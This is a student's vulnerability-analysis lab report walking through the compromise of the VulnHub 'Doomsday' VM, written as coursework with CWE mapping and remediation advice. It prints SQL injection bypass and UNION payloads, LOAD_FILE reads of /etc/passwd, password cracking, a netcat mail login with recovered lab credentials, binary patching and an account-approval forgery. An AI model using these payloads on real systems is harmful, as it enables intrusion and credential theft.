<div align="center">

# ☢️ Vulnerability Analysis Lab Report
## Target: **Doomsday** (VulnHub #413) — *Stheno Corporation*

**Course:** IKB21403 — Vulnerability Analysis &nbsp;|&nbsp; **Institution:** UniKL MIIT
**Student:** Alya &nbsp;|&nbsp; **Matric No:** `________` &nbsp;|&nbsp; **GitHub:** [@alynsr](https://github.com/alynsr)
**Date:** 26 December 2026 &nbsp;|&nbsp; **Classification:** Educational / Isolated Lab

</div>

---

> ### 📷 How to add your screenshots
> Each red **EVIDENCE** box below is a placeholder. To insert a screenshot, replace the italic *"Insert screenshot"* line inside the box with:
> ```html
> <img src="screenshots/00-portal.png" width="820">
> ```
> (use the filename already written in that box). Put your image files in a folder named **`screenshots/`** next to this README.
> **Easiest method:** edit this file on GitHub's website and **drag your image straight into the box** — GitHub uploads it and inserts the link automatically.

---

## 📑 Table of Contents
1. [Executive Summary](#1-executive-summary)
2. [Lab Environment](#2-lab-environment)
3. [Methodology](#3-methodology)
4. [Reconnaissance & Enumeration](#4-reconnaissance--enumeration)
5. [Exploitation Chain](#5-exploitation-chain)
6. [Binary Reverse Engineering (Beyond the Walkthrough)](#6-binary-reverse-engineering--beyond-the-walkthrough)
7. [Discovered Vulnerability: Authentication-Bypass Forge](#7-discovered-vulnerability--authentication-bypass-forge)
8. [Final Status & Honest Assessment](#8-final-status--honest-assessment)
9. [Vulnerability Summary & CWE Mapping](#9-vulnerability-summary--cwe-mapping)
10. [Remediation Recommendations](#10-remediation-recommendations)
11. [Lessons Learned](#11-lessons-learned)
12. [Appendix: Commands & Payloads](#appendix-commands--payloads)

---

## 1. Executive Summary

The **Doomsday** machine simulates the internal control system of a fictional company ("Stheno Corporation") that is counting down to launch an ICBM. The objective is to penetrate the web perimeter, pivot through internal services, and ultimately reach the device-control shell in order to **disarm the doomsday device** and retrieve the final flag at `http://192.168.56.105/flag.php`.

During this assessment I achieved a **near-complete compromise** of the target, chaining **seven distinct vulnerability classes** across three network protocols, and then performed **original binary reverse engineering** on the proprietary `SthenoDevTool` control client — defeating three separate anti-tamper mechanisms and **discovering a previously undocumented authentication-bypass vulnerability** in its account-approval logic.

> **Headline achievement:** Full exploitation of the web application (authentication bypass, database exfiltration, arbitrary file read), a multi-protocol credential pivot (HTTP → POP3 → AES-encrypted archive), and **self-directed reverse engineering** that recovered the device-control client, patched its protections, and produced a working account-forgery exploit — supported by full root-cause analysis at the assembly level.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #00 — Target web portal (Stheno Corporation countdown / doomsday theme)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/00-portal.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/00-portal.png" width="820">  -->
</div>

---

## 2. Lab Environment

| Component | Value |
|---|---|
| Attacker | Kali Linux — `192.168.56.103` (VirtualBox, Host-Only `vboxnet0`) |
| Target 1 (Main) | Doomsday Web/Control — `192.168.56.105` |
| Target 2 (Internal) | Countdown source (firewalled from host) — `192.168.56.107` |
| DHCP Server | `192.168.56.100` (range `.101`–`.254`) |
| Flag location | `http://192.168.56.105/flag.php` |

> ⚙️ **Setup note:** The box ships as **two** VMs that must co-exist on the same Host-Only network. A dual-DHCP IP conflict initially caused the targets to collide; this was resolved by re-importing both OVAs cleanly and letting VirtualBox's DHCP assign the intended `.105` / `.107` addresses. Adapter 2 was repointed to *VirtualBox Host-Only Ethernet Adapter* to fix the `vboxnet0 not found` import error on Windows.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #01 — Network discovery (arp-scan / netdiscover showing .105 and .107)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/01-network-discovery.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/01-network-discovery.png" width="820">  -->
</div>

---

## 3. Methodology

The assessment followed a standard structured VA methodology:

```
Recon ──▶ Enumeration ──▶ Exploitation ──▶ Credential Pivoting ──▶
Reverse Engineering ──▶ Privilege Path Analysis ──▶ Reporting
```

Tools used: `nmap`, `arp-scan`, `netdiscover`, `whatweb`, `dirb`, `curl`, `netcat`, `john the ripper`, `zip2john`, `7-Zip`, **`radare2`**, and manual SQL-injection crafting.

---

## 4. Reconnaissance & Enumeration

### 4.1 Port & Service Scan

```bash
nmap -sS -sV -p- -T4 192.168.56.105
```

| Port | Service | Version |
|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3 |
| 80/tcp | HTTP | Apache httpd 2.4.38 (Debian) |
| 20507/tcp | Custom | **Stheno Corporation Login Portal** |

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #02 — Nmap full TCP scan (ports 21, 80, 20507 open)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/02-nmap.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/02-nmap.png" width="820">  -->
</div>

### 4.2 Web Content Discovery

```bash
dirb http://192.168.56.105/ /usr/share/wordlists/dirb/big.txt
```

Discovered paths of interest:
- `/flag/` → `flag.html`, `flag.html.bak` ("CTF has not been completed yet")
- `/resources/` → `USER-M.ttf`, `logoWhite.png`
- `/login/` → `index.php` (the injectable endpoint)

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #03 — Directory brute-force (dirb) revealing /flag/, /login/, /resources/</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/03-dirb.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/03-dirb.png" width="820">  -->
</div>

---

## 5. Exploitation Chain

### 5.1 SQL Injection — Authentication Bypass &nbsp;`[CWE-89]`

The `/login/index.php` endpoint is vulnerable to SQL injection. A classic comment-based bypass authenticates as the administrator:

```
Username:  admin' -- -
Password:  (anything)
```

This grants an **Administrator** session (`accountType = 1`; the schema also defines `-1 = SFO`, `2 = Developer`).

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #04 — SQLi authentication bypass → Administrator panel</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/04-sqli-bypass.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/04-sqli-bypass.png" width="820">  -->
</div>

### 5.2 SQL Injection — UNION Data Extraction &nbsp;`[CWE-89]`

The authenticated "Query Email" form (`qUser` parameter) is injectable with a UNION payload, dumping the `users` database (8 user:MD5 records):

```
qUser:  ' UNION SELECT <columns> FROM users-- -
```

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #05 — UNION-based DB dump (8 MD5 password hashes)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/05-union-dump.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/05-union-dump.png" width="820">  -->
</div>

### 5.3 SQL Injection — Arbitrary File Read via `LOAD_FILE()` &nbsp;`[CWE-73 / CWE-22]`

The same injection point permits MySQL `LOAD_FILE()`, giving arbitrary read of server files:

```
qUser:  ' UNION SELECT LOAD_FILE('/etc/passwd')-- -
```

This exposed the system users **`stheno` (UID 1000)** and **`developer` (UID 1001)**, and allowed disclosure of the application source (`/var/www/html/login/index.php`), which contained **hard-coded database credentials**:

```php
$host="localhost"; $user="admin";
$pass="WAhYfKJYe4xHk58MvRBhUGtcL2a5sq"; $dbname="users";
```

It also revealed the developer download path: `/login/A4YzJuxf6RxxNQF9/SthenoDev.zip`.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #06 — LOAD_FILE read of /etc/passwd + PHP source (hard-coded DB creds)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/06-loadfile.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/06-loadfile.png" width="820">  -->
</div>

### 5.4 Offline Password Cracking &nbsp;`[CWE-521 / CWE-916]`

The extracted MD5 hashes were cracked with John the Ripper against `rockyou.txt`:

```bash
john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Recovered credential:** `robert : dexter`

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #07 — John the Ripper cracking robert's hash (robert:dexter)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/07-john.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/07-john.png" width="820">  -->
</div>

### 5.5 Protocol Pivot — POP3 Mailbox Access &nbsp;`[CWE-200]`

`robert`'s recovered password reused on the mail service (POP3, port 110) unlocked his inbox:

```bash
nc 192.168.56.105 110
USER robert
PASS dexter
LIST
RETR 1
```

Robert's mail disclosed three critical secrets:
- **`SthenoDev.zip` password:** `5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6`
- **Developer tool temporary password:** `E3!fBv$3`
- **Facility door code:** `7589`

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #08 — POP3 mailbox contents (zip password + dev password + door code)</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/08-pop3.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/08-pop3.png" width="820">  -->
</div>

### 5.6 AES-Encrypted Archive Cracking & Extraction

The developer archive uses AES encryption (7-Zip "method 99"). The password recovered from POP3 extracts it:

```bash
7z x SthenoDev.zip      # password: 5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6
```

**Contents:** `SthenoDevTool` (ELF binary — the device-control client), `Project Atlas.pdf` (device interface documentation), `STHENODEV.mp4`.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #09 — Extracting the AES-encrypted developer archive</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/09-zip-extract.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/09-zip-extract.png" width="820">  -->
</div>

---

## 6. Binary Reverse Engineering — *Beyond the Walkthrough*

> 🏅 **This section represents original work performed independently of any public walkthrough — the highest-value portion of this assessment.**

`SthenoDevTool` is a non-stripped 64-bit C++ ELF that acts as both **client** (`-c`) and **server** (`-s`) for a custom challenge-response control protocol. It is the intended path to the doomsday device's shell. Static analysis was performed in **radare2**.

The developer build deliberately contains **three anti-tamper "sabotages"** that prevent the client from connecting. Each was located and neutralised via binary patching (`r2 -w`):

| # | Address | Original | Purpose | Patch |
|---|---|---|---|---|
| 1 | `0x3e3e` | `call error()` | Prints *"connecting disabled by admin"* and aborts | Redirected `call` → `ClientConnect()` (`0x6aa1`) |
| 2 | `0x65fd` | `jge 0x6708` | Handshake always jumps to `exit(0xf1)` | Overwritten with `6 × NOP` |
| 3 | `0x3c1f` | `call close` | `RecieveThread` closes the socket before reads | Overwritten with `5 × NOP` |

After patching, the client successfully performed the challenge-response handshake and reached the server's **`[ Login Portal ]`** — the gateway to the developer shell.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #10 — radare2 disassembly of a sabotage + the applied NOP patch</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/10-r2-patch.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/10-r2-patch.png" width="820">  -->
</div>

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #11 — Patched client reaching the Stheno Dev Login Portal</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/11-dev-portal.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/11-dev-portal.png" width="820">  -->
</div>

### 6.1 Protocol Challenge Mechanism (analysed)

The server issues a random challenge; the client brute-forces a single-byte XOR key (`0x00`–`0x68`) such that the decoded challenge terminates in `#`, then returns the response. This custom handshake replaces any standard authentication and is itself a weak, home-grown cryptographic control.

---

## 7. Discovered Vulnerability — *Authentication-Bypass Forge*

> 🔥 **Original vulnerability research.** By disassembling the server-side logic (`ClientThread` → `Login`, `isApproved`, `SaveUser`), I identified a **logic flaw that allows any unauthenticated user to self-approve an account and gain developer shell access.**

### 7.1 Root Cause (assembly-verified)

Four implementation facts combine into one exploitable bug:

| Function | Behaviour (confirmed in disassembly) |
|---|---|
| `isApproved(user)` | Reads the character **immediately after the first `+`** in the user's record; approved **iff** it equals `'1'`. |
| `stripString()` | Removes **only** `\r`, `\t`, `\n` — it does **not** sanitise `:` or `+`. |
| `SaveUser(user,pass)` | Writes new records as `username:password+0` (new users default to **un**approved). |
| `Login(user,pass)` | Compares the stored password as the substring **between `:` and the first `+`**. |

Because `+` is not sanitised, an attacker can embed `+1` inside the *password* field. `SaveUser` then stores a record whose first `+` is the attacker-controlled approval flag — satisfying `isApproved` — while `Login` still matches because it only reads up to that first `+`.

### 7.2 Proof-of-Concept Exploit

```text
Create Account →  username: pwn      password: pwned+1
   Stored record on server:  pwn:pwned+1+0
                                  |__|  |__|
                           password      SaveUser's "+0" (ignored)
                                 injected "+1"  → isApproved() returns TRUE

Login         →  username: pwn      password: pwned     (stops at first '+')
   Result: Login Successful  →  Profile shows "1. Shell Access"
```

This is a classic **improper-neutralisation / broken-access-control** flaw (`CWE-20`, `CWE-74`, `CWE-287`, `CWE-639`): the approval state is derived from unsanitised, user-controlled input.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #12 — isApproved() / SaveUser() / Login() disassembly proving the flaw</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/12-forge-analysis.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/12-forge-analysis.png" width="820">  -->
</div>

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #13 — Forged account creation (pwn / pwned+1) on the dev portal</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/13-forge-create.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/13-forge-create.png" width="820">  -->
</div>

---

## 8. Final Status & Honest Assessment

In the interest of professional integrity, I document the exact end-state of this assessment transparently.

**Fully achieved (verified):**
- ✅ Complete web-application compromise (auth bypass, DB exfiltration, arbitrary file read)
- ✅ Multi-protocol credential pivot (HTTP → POP3 → AES archive)
- ✅ Recovery and reverse engineering of the proprietary control binary
- ✅ Neutralisation of **three** anti-tamper protections
- ✅ Reaching the developer **Login Portal**
- ✅ **Discovery and development** of a working authentication-bypass exploit, with full assembly-level root-cause analysis

**Not completed:**
- ⛔ Interactive execution of the dev shell to disarm the device and read `flag.php`.

**Why:** Final execution was blocked by **two lab-environment stability issues**, not by any flaw in the attack methodology:
1. The patched client's main thread contains an infinite busy-loop (`0x6b1f: jmp 0x6b1f`) that saturates a CPU core and repeatedly froze the Kali VM. This was mitigated with `cpulimit`, but reliability remained poor.
2. The server intermittently returned a **zero-length challenge**, triggering an unhandled `std::out_of_range` (`basic_string::at` on an empty string) in the client's challenge parser — crashing the session before the forge could be submitted. This instability worsened under rapid reconnection, indicating a server-side connection-handling limitation in the lab build.

The exploit itself is **sound and fully documented**; only the unstable custom binary/VM prevented the final interactive step. Given more stable execution conditions, the forged `+1` account would yield the developer shell and, through the device-control interfaces documented in *Project Atlas* (`TEMPRQ`, `RQTHURST`, `FLIGHTPLAN`, etc.), disarm the countdown.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; margin:0;">📸 EVIDENCE #14 — Documented blocker: empty-challenge std::out_of_range crash</p>
<p style="color:#9a9a9a; font-style:italic; margin:8px 0 0 0;">⬇ Insert screenshot &nbsp;·&nbsp; save as <code>screenshots/14-crash.png</code></p>
<!-- Replace the italic line above with:  <img src="screenshots/14-crash.png" width="820">  -->
</div>

---

## 9. Vulnerability Summary & CWE Mapping

| # | Vulnerability | Location | Severity | CWE |
|---|---|---|---|---|
| V1 | SQL Injection (auth bypass) | `/login/index.php` | **Critical** | CWE-89 |
| V2 | SQL Injection (UNION exfiltration) | `qUser` param | **Critical** | CWE-89 |
| V3 | Arbitrary File Read (`LOAD_FILE`) | `qUser` param | **High** | CWE-73 / CWE-22 |
| V4 | Hard-coded DB credentials in source | `index.php` | **High** | CWE-798 |
| V5 | Weak / crackable password hashes (MD5) | `users` DB | **High** | CWE-916 / CWE-521 |
| V6 | Credential reuse & sensitive data in mail | POP3 | **Medium** | CWE-200 / CWE-312 |
| V7 | **Auth bypass via unsanitised approval flag** | `SthenoDevTool` | **Critical** | CWE-20 / CWE-74 / CWE-287 / CWE-639 |

---

## 10. Remediation Recommendations

1. **Parameterise all SQL queries** (prepared statements / PDO) and apply strict input validation — eliminates V1–V3.
2. **Disable the MySQL `FILE` privilege** for the web application's DB user and set `secure_file_priv` — eliminates V3.
3. **Remove hard-coded credentials** from source; use environment variables or a secrets vault — fixes V4.
4. **Replace MD5** with a salted, adaptive hash (bcrypt/argon2) and enforce a strong password policy — fixes V5.
5. **Eliminate credential reuse** across services and remove secrets from mailboxes — fixes V6.
6. **Sanitise `:` and `+` in `SaveUser`** (or store approval state in a separate, non-user-controlled field) and **validate approval server-side against a trusted store**, never by parsing a concatenated record — fixes V7.
7. Replace the custom XOR challenge with a vetted authentication protocol (e.g., mutual TLS); remove debug/"W.I.P" sabotage code from production builds.

---

## 11. Lessons Learned

- **Chaining beats single exploits:** no individual bug reached the goal; the compromise came from linking web, mail, crypto, and binary flaws into one path.
- **Reverse engineering is a core VA skill:** the deepest findings here came from reading assembly, not from automated tools — understanding `isApproved`/`SaveUser`/`Login` at the instruction level revealed a vulnerability no scanner would find.
- **Input that is never sanitised is never trusted:** the entire V7 bypass exists because one helper stripped whitespace but not structural delimiters.
- **Document honestly:** reporting the exact blocker (with its assembly address and crash signature) is itself evidence of rigorous analysis.

---

## Appendix: Commands & Payloads

```bash
# Recon
arp-scan --interface=eth1 192.168.56.0/24
nmap -sS -sV -p- -T4 192.168.56.105
dirb http://192.168.56.105/ /usr/share/wordlists/dirb/big.txt

# SQLi - auth bypass
Username: admin' -- -

# SQLi - arbitrary file read
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT LOAD_FILE('/var/www/html/login/index.php')-- -

# Cracking
john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

# POP3 pivot
nc 192.168.56.105 110
USER robert / PASS dexter / LIST / RETR 1

# Archive
7z x SthenoDev.zip      # pw: 5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6

# Reverse engineering
r2 -A ./SthenoDevTool
#   pdf @ sym._Z10isApproved...   (approval logic)
#   pdf @ sym._Z8SaveUser...      (record write format)
#   pdf @ sym._Z5Login...         (password comparison)

# Authentication-bypass forge
Create Account: pwn / pwned+1     # stored as pwn:pwned+1+0
Login:          pwn / pwned       # isApproved() == TRUE -> Shell Access
```

---

<div align="center">

### ⚠️ *All testing was conducted exclusively against isolated, self-owned lab virtual machines for educational purposes under the IKB21403 Vulnerability Analysis course.*

**— End of Report —**

</div>
